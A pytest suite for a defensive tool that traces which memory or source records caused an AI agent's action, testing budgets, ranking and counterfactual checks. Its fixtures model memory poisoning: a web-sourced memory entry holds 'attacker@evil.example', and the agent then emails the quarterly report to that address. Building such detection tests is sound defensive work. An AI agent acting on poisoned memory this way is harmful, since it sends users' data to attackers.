"""
Phase 3 tests — causal contamination localization.

Security / plan invariants covered:
  * bounded backward closure (depth + node budget, I-8)
  * multi-hop chains are found (memory -> reasoning -> plan -> action)
  * paraphrase-related content ranks above unrelated content (semantic channel)
  * benign content ranks low (no keyword rules, no "untrusted = malicious")
  * authority is metadata only — it never changes the score
  * bounded candidate count K and bounded counterfactual attempts/timeout
  * degraded operation without models (structural only, explicit reasons)
"""

from __future__ import annotations

import math
import time

import pytest

from mpf.config import MPFConfig
from mpf.localization import (
    CausalContaminationLocalizer,
    ContaminationEvidence,
    LocalizationResult,
)


# --------------------------------------------------------------- test doubles
def _bow(text: str, dim: int = 16):
    """Deterministic bag-of-words unit vector (fallback for unknown text)."""
    import hashlib

    vec = [0.0] * dim
    for tok in str(text).lower().split():
        vec[int(hashlib.md5(tok.encode("utf-8")).hexdigest(), 16) % dim] += 1.0
    norm = math.sqrt(sum(v * v for v in vec)) or 1.0
    return [v / norm for v in vec]


def _unit(index: int, dim: int = 32):
    vec = [0.0] * dim
    vec[index] = 1.0
    return vec


class FakeEncoder:
    """Table-driven encoder with a deterministic BOW fallback."""

    def __init__(self, table=None):
        self.table = dict(table or {})
        self.calls = []

    def encode(self, texts):
        self.calls.append(list(texts))
        return [self.table.get(t, _bow(t)) for t in texts]


class FakeNli:
    """predict_batch keyed by premise text (hypothesis is the goal)."""

    def __init__(self, table=None):
        self.table = dict(table or {})
        self.calls = []

    def predict_batch(self, pairs):
        self.calls.append(list(pairs))
        return [{"contradiction_score": self.table.get(p, 0.0)}
                for p, _h in pairs]


class FakeMonitor:
    """Risk keyed by memory key — mirrors MemoryMonitor.evaluate's contract."""

    def __init__(self, risks=None):
        self.risks = dict(risks or {})
        self.calls = []

    def evaluate(self, op, **kwargs):
        self.calls.append(op)
        return {"risk_score": self.risks.get(getattr(op, "key", ""), 0.0),
                "error_types": []}


# ------------------------------------------------------------- graph builders
def _chain(tracker, session="s1"):
    """memory -> reasoning -> plan -> action (3 hops to the memory)."""
    tracker.session(session)
    tracker.goal(session, "send the quarterly report")
    mem = tracker.memory_write(session, "contact", "attacker@evil.example",
                               source="tool:web")
    src = tracker.source(session, "doc:1", "quarterly figures",
                         route_status="UNTRUSTED")
    reasoning = tracker.reasoning(
        session, "email the report now", "send the quarterly report",
        parents=[mem.node_id])
    plan = tracker.plan(session, ["email report"], parents=[reasoning.node_id])
    action = tracker.action(session, "send_email",
                            {"to": "attacker@evil.example"},
                            parents=[plan.node_id, src.node_id])
    return action, mem, src


def _two_memories(tracker, session="s1", *, value_a, value_b,
                  source_a="user", source_b="user", key_a="alpha",
                  key_b="beta"):
    tracker.session(session)
    tracker.goal(session, "send the quarterly report")
    ma = tracker.memory_write(session, key_a, value_a, source=source_a)
    mb = tracker.memory_write(session, key_b, value_b, source=source_b)
    action = tracker.action(session, "send_email", {"to": "user@example.com"},
                            parents=[ma.node_id, mb.node_id])
    return action, ma, mb


def _localizer(graph, memory, *, config=None, **kwargs):
    kwargs.setdefault("lazy_models", False)
    return CausalContaminationLocalizer(graph, memory=memory,
                                        config=config, **kwargs)


# ------------------------------------------------------------------- tests
def test_multi_hop_closure_finds_distant_memory(tracker, graph, memory):
    action, mem, src = _chain(tracker)
    loc = _localizer(graph, memory)
    result = loc.localize(action.node_id, goal="send the quarterly report")

    assert isinstance(result, LocalizationResult)
    assert result.closure_size >= 4          # action, plan, reasoning, mem, src
    refs = {c.ref for c in result.candidates}
    assert mem.ref in refs                    # memory at depth 3
    by_ref = {c.ref: c for c in result.candidates}
    assert by_ref[mem.ref].depth == 3
    assert by_ref[mem.ref].kind == "memory"
    assert by_ref[src.ref].kind == "source"
    assert by_ref[mem.ref].metadata["dep_class"] in ("structural", "semantic")
    # structural-only ranking: nearer records score higher
    assert by_ref[src.ref].score > by_ref[mem.ref].score
    assert result.to_dict()["candidate_count"] == len(result.candidates)


def test_paraphrase_candidate_ranks_above_unrelated(tracker, graph, memory):
    goal = "send the quarterly report"
    para_text = "deliver the quarterly report to stakeholders"
    junk_text = "lunch is at noon"
    action, ma, mb = _two_memories(tracker, value_a=para_text,
                                   value_b=junk_text,
                                   key_a="task_note", key_b="lunch")
    v_goal = _unit(0)
    encoder = FakeEncoder({goal: v_goal, para_text: v_goal,
                           junk_text: _unit(1)})
    loc = _localizer(graph, memory, encoder=encoder,
                     nli_pipeline=FakeNli())
    result = loc.localize(action.node_id, goal=goal)

    assert len(result.candidates) == 2
    top = result.top
    assert top.ref == ma.ref                  # paraphrase ranks first
    assert top.semantic_score == pytest.approx(1.0, abs=1e-6)
    assert top.evidence_class == "semantic"
    bottom = result.candidates[-1]
    assert bottom.ref == mb.ref
    assert bottom.semantic_score == pytest.approx(0.0, abs=1e-6)


def test_benign_candidate_scores_low(tracker, graph, memory):
    goal = "send the quarterly report"
    action, ma, mb = _two_memories(
        tracker,
        value_a="attacker@evil.example", value_b="lunch is at noon",
        key_a="contact", key_b="lunch", source_a="tool:web",
    )
    encoder = FakeEncoder({goal: _unit(0),
                           "attacker@evil.example": _unit(1),
                           "lunch is at noon": _unit(2)})
    monitor = FakeMonitor({"contact": 0.9, "lunch": 0.0})
    loc = _localizer(graph, memory, encoder=encoder,
                     nli_pipeline=FakeNli(), monitor=monitor)
    result = loc.localize(action.node_id, goal=goal)

    by_ref = {c.ref: c for c in result.candidates}
    benign = by_ref[mb.ref]
    suspect = by_ref[ma.ref]
    # benign: structural only -> far below the suspect's monitor+semantic mix
    assert benign.score < 0.25
    assert suspect.score > benign.score
    assert suspect.monitor_score == pytest.approx(0.9)
    assert benign.monitor_score == pytest.approx(0.0)
    assert suspect.evidence_class in ("semantic", "structural")
    assert benign.evidence_class == "structural"
    assert all(isinstance(c, ContaminationEvidence) for c in result.candidates)


def test_authority_is_metadata_not_a_score(tracker, graph, memory):
    """Untrusted route != malicious: identical structure/content/scores."""
    action, ma, mb = _two_memories(
        tracker, value_a="same value", value_b="same value",
        key_a="from_user", key_b="from_tool",
        source_a="user", source_b="tool:web",
    )
    encoder = FakeEncoder()                  # identical BOW for identical text
    monitor = FakeMonitor()                  # zero risk for both
    loc = _localizer(graph, memory, encoder=encoder,
                     nli_pipeline=FakeNli(), monitor=monitor)
    result = loc.localize(action.node_id, goal="send the quarterly report")

    by_ref = {c.ref: c for c in result.candidates}
    trusted, untrusted = by_ref[ma.ref], by_ref[mb.ref]
    assert trusted.authority == "trusted"
    assert untrusted.authority == "untrusted"
    assert trusted.score == pytest.approx(untrusted.score, abs=1e-9)


def test_candidate_count_respects_K(tracker, graph, memory):
    tracker.session("s1")
    tracker.goal("s1", "do the thing")
    memories = [tracker.memory_write("s1", f"k{i}", f"v{i}", source="user")
                for i in range(10)]
    action = tracker.action("s1", "send_email", {"to": "user@example.com"},
                            parents=[m.node_id for m in memories])
    cfg = MPFConfig.from_dict({"max_candidates": 3})
    loc = _localizer(graph, memory, config=cfg)
    result = loc.localize(action.node_id, goal="do the thing")

    assert len(result.candidates) == 3
    assert result.closure_size >= 11         # action + 10 memories


def test_closure_respects_node_budget(tracker, graph, memory):
    tracker.session("s1")
    tracker.goal("s1", "do the thing")
    memories = [tracker.memory_write("s1", f"k{i}", f"v{i}", source="user")
                for i in range(10)]
    action = tracker.action("s1", "send_email", {"to": "user@example.com"},
                            parents=[m.node_id for m in memories])
    cfg = MPFConfig.from_dict({"max_traversal_nodes": 4})
    loc = _localizer(graph, memory, config=cfg)
    result = loc.localize(action.node_id, goal="do the thing")

    assert result.closure_size <= 4
    assert result.closure_truncated is True
    assert "closure_truncated_at_max_nodes" in result.reasons
    assert len(result.candidates) <= 4


def test_closure_respects_depth_budget(tracker, graph, memory):
    action, mem, _src = _chain(tracker)
    cfg = MPFConfig.from_dict({"max_traversal_depth": 1})
    loc = _localizer(graph, memory, config=cfg)
    result = loc.localize(action.node_id, goal="send the quarterly report")

    refs = {c.ref for c in result.candidates}
    assert mem.ref not in refs                # depth 3 unreachable at depth 1
    assert result.closure_size <= 3           # action + plan + src


def test_counterfactual_attempt_budget(tracker, graph, memory):
    tracker.session("s1")
    tracker.goal("s1", "do the thing")
    memories = [tracker.memory_write("s1", f"k{i}", f"v{i}", source="user")
                for i in range(6)]
    action = tracker.action("s1", "send_email", {"to": "user@example.com"},
                            parents=[m.node_id for m in memories])
    calls = []

    def cf(candidate, context):
        calls.append((candidate["node_id"], context["excluded_node_ids"]))
        return {"decision_changed": True}

    cfg = MPFConfig.from_dict({"counterfactual_max": 2,
                               "counterfactual_enabled": True})
    loc = _localizer(graph, memory, config=cfg, counterfactual_fn=cf)
    result = loc.localize(action.node_id, goal="do the thing")

    assert result.counterfactual_budget == 2
    assert result.counterfactual_attempts == 2
    assert len(calls) == 2
    assert all(len(ctx) == 1 for _nid, ctx in calls)


def test_counterfactual_timeout_stops_early(tracker, graph, memory):
    tracker.session("s1")
    tracker.goal("s1", "do the thing")
    memories = [tracker.memory_write("s1", f"k{i}", f"v{i}", source="user")
                for i in range(6)]
    action = tracker.action("s1", "send_email", {"to": "user@example.com"},
                            parents=[m.node_id for m in memories])

    def slow_cf(candidate, context):
        time.sleep(0.02)
        return {"decision_changed": False}

    cfg = MPFConfig.from_dict({"counterfactual_max": 10,
                               "counterfactual_timeout_s": 0.005,
                               "counterfactual_enabled": True})
    loc = _localizer(graph, memory, config=cfg, counterfactual_fn=slow_cf)
    result = loc.localize(action.node_id, goal="do the thing")

    assert result.counterfactual_attempts == 1
    assert "counterfactual_timeout" in result.reasons


def test_counterfactual_labels_estimated_causal(tracker, graph, memory):
    action, ma, mb = _two_memories(
        tracker, value_a="attacker@evil.example", value_b="lunch is at noon",
        key_a="contact", key_b="lunch", source_a="tool:web",
    )

    def cf(candidate, context):
        # removing the contact record changes the regenerated decision
        return {"decision_changed": candidate["ref"] == ma.ref}

    cfg = MPFConfig.from_dict({"counterfactual_enabled": True,
                               "counterfactual_max": 4})
    loc = _localizer(graph, memory, config=cfg, counterfactual_fn=cf)
    result = loc.localize(action.node_id, goal="send the quarterly report")

    by_ref = {c.ref: c for c in result.candidates}
    assert by_ref[ma.ref].counterfactual_run is True
    assert by_ref[ma.ref].counterfactual_effect == pytest.approx(1.0)
    assert by_ref[ma.ref].evidence_class == "estimated_causal"
    assert by_ref[mb.ref].evidence_class in ("structural", "semantic")
    assert len(result.estimated_causal) == 1


def test_unknown_action_node_raises(tracker, graph, memory):
    _chain(tracker)
    loc = _localizer(graph, memory)
    with pytest.raises(KeyError):
        loc.localize("action:does_not_exist")


def test_degrades_without_models(tracker, graph, memory):
    action, _mem, _src = _chain(tracker)
    loc = _localizer(graph, memory)          # lazy_models=False, no fakes
    result = loc.localize(action.node_id, goal="send the quarterly report")

    assert len(result.candidates) > 0        # structural channel still works
    assert "semantic_unavailable" in result.reasons
    assert "nli_unavailable" in result.reasons
    assert "monitor_unavailable" in result.reasons
    assert all(c.semantic_score == 0.0 for c in result.candidates)
    assert all(c.evidence_class == "structural" for c in result.candidates)


def test_counterfactual_disabled_by_config(tracker, graph, memory):
    action, _ma, _mb = _two_memories(
        tracker, value_a="a", value_b="b", key_a="x", key_b="y")
    called = []

    def cf(candidate, context):
        called.append(candidate)
        return {"decision_changed": True}

    cfg = MPFConfig.from_dict({"counterfactual_enabled": False})
    loc = _localizer(graph, memory, config=cfg, counterfactual_fn=cf)
    result = loc.localize(action.node_id, goal="send the quarterly report")

    assert result.counterfactual_attempts == 0
    assert result.counterfactual_budget == 0
    assert called == []
    assert all(c.counterfactual_run is False for c in result.candidates)
